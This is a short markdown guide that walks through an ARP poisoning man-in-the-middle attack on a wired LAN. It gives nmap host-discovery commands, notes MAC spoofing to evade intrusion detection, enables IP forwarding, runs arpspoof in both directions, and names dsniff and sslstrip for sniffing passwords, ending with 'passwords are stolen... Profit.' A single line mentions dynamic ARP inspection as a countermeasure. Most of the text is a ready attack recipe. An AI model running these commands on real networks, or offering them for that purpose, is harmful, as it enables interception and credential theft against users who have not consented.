This guide is a basic walk-through on how to perform an ARP poisoning attack against a wired LAN.

### Kill Chain

1. Reconnaissance: determine IPv4 addresses
<details><summary>Techniques</summary>

By the way, this stuff is illegal.

<ul>
<li><a href="https://en.wikipedia.org/wiki/Social_engineering_(security)">Social engineering</a></li>
<li><a href="https://tools.kali.org/information-gathering/nmap">nmap</a>: <code>nmap -sP $network</code> 
  <ul>
  Most often, your target is a class-C network. You should provide a network ID.
  <li>Scan the entire subnet: <code>$network="192.168.0.0/24"</code> will scan for all online hosts on the range from 192.168.0.0 through 192.168.0.255.</li>
  <li>Alternatively, narrow your search: <code>$network="192.168.0.1-15"</code> will scan through the specific IP addresses 192.168.0.1 through 192.168.0.15.</li>
nmap can be used with evasive solutions such as mac address spoofing to avoid intrusion detection systems.
  </ul>
</li>
</ul>
</details>
<br />

2. Attack: **man in the middle (MitM)**
3. Compromise: [network analysis utility](#step-3-packet-sniffing)
4. Report: avoid untrusted/unencrypted connections.
<details><summary>Countermeasures</summary>
Dynamic ARP inspection (DAI) can detect ARP poisoning on enterprise-grade switches.
</details>


## Step 1. IP forwarding

```sh
sysctl -w  net.ipv4.ip_forward=1
```

Or:

```sh
echo 1 > /proc/sys/net/ipv4/ip_forward
```

## Step 2. ARP spoofing

`server.ip` can be either

- the network *gateway*, if the client is attempting to connect to the internet
- an *IP address*, if the server is on the client's LAN.

```sh
arpspoof -i eth0 -t client.ip server.ip
arpspoof -i eth0 -t server.ip client.ip
```

- `-t` specifies the target. See `man arpspoof`.
- `-i` specifies the interface. The command `ip addr show` lists the available network interfaces.

Optionally, append ` & > /dev/null` to run the jobs in the background and suppress output.

<details><summary>Clear ARP cache on a Linux client</summary>
<pre>ip -s -s neigh flush all</pre>
</details>

## Step 3. Packet sniffing

Choose a network analysis utility.

- **dsniff**
<details><summary>high level password sniffing</summary>
From Wikipedia: 

<blockquote>[dsniff] handles FTP, Telnet, SMTP, HTTP, POP, poppass, NNTP, IMAP, SNMP, LDAP, Rlogin, RIP, OSPF, PPTP MS-CHAP, NFS, VRRP, YP/NIS, SOCKS, X11, CVS, IRC, AIM, ICQ, Napster, PostgreSQL, Meeting Maker, Citrix ICA, Symantec pc Anywhere, NAI Sniffer, Microsoft SMB, Oracle SQL*Net, Sybase[,] and Microsoft SQL protocols.</blockquote>
</details>
<br>

- [**sslstrip**](https://tools.kali.org/information-gathering/sslstrip): could be used to steal website passwords over TLS connections. Fails against HSTS.
- **tcpdump**: low level network logging
- [**wireshark**](https://github.com/jennydaman/twlinux/wiki/Spying-on-HTTP-using-Wireshark): easy to use cross-platform GUI.

### Next steps

1. Wait for network activity
2. passwords are stolen
3. ????
4. Profit.

***** 

Sources

- https://www.linux.com/learn/beginners-guide-nmap
- http://www.ciscopress.com/articles/article.asp?p=1181682&seqNum=8
- https://null-byte.wonderhowto.com/how-to/hack-like-pro-conduct-simple-man-middle-attack-0147291/
- https://su2.info/doc/arpspoof.php
- https://en.wikipedia.org/wiki/DSniff
